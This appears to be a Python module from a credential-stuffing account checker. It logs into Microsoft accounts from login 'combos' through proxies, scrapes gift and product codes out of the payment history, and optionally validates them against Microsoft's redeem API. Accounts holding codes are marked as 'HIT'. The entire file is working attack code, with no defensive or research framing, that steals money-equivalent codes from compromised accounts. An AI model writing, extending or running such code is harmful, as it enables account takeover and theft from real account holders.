"""Xbox / store gift codes lifted out of the payment history.

Same idea as Void's ``codes_puller.go`` + ``codechecker.go``: scan the
purchase data, keep every ``giftCode``, optionally validate each code against
the redeem API.  The store's payment delegate payload rarely carries gift
codes, so an empty result is normal — this module no longer fails the run.
"""
from __future__ import annotations

import json
from typing import Optional

from ..models import Combo, Result, Status
from . import extract
from .account import fetch_payment
from .base import BaseModule, Ctx
from .ms_auth import get_account_token, get_token

CODE_STATUS_URL = "https://buynow.production.store-web.dynamics.com/v1.0/Redeem/LookupToken/"


class XboxCodesModule(BaseModule):
    name = "xboxcodes"
    label = "Order codes"
    description = "Pull gift/product codes out of the order history (optionally validate)"
    icon = "🔑"
    aliases = ("codes", "xboxcodes")

    def check(self, combo: Combo, ctx: Ctx, proxy: Optional[str] = None) -> Result:
        opts = ctx.config.module_opts(self.name)
        validate = bool(opts.get("validate", False))

        get_account_token(ctx, combo, proxy)
        token = get_token(ctx, combo, proxy, "payment")
        if not token:
            return self.result(combo, Status.VALID, "login ok, payment token refused",
                               proxy or "")

        tx, _instr = fetch_payment(ctx, combo, proxy)
        rows = extract.payment_transactions(tx)["orders"]

        codes = list(extract.gift_codes(json.dumps(tx or {})))
        for row in rows:
            code = str(row.get("gift_code") or "")
            if code and code not in codes:
                codes.append(code)

        verified = []
        if validate and codes:
            client = ctx.client(proxy)
            headers = {
                "Authorization": f"Bearer {token}",
                "Content-Type": "application/json",
                "Accept": "application/json",
            }
            for code in codes[:10]:
                try:
                    probe = client.post(CODE_STATUS_URL, json={"token": code}, headers=headers)
                    if probe.status == 200:
                        verified.append(code)
                except Exception:
                    continue

        status = Status.HIT if codes else Status.VALID
        detail = f"{len(codes)} code(s)" if codes else "no codes found"
        return self.result(
            combo, status, detail, proxy or "",
            codes=", ".join(codes[:25]) or None,
            code_count=len(codes) or None,
            orders=len(rows) or None,
            validated=", ".join(verified) or None,
        )
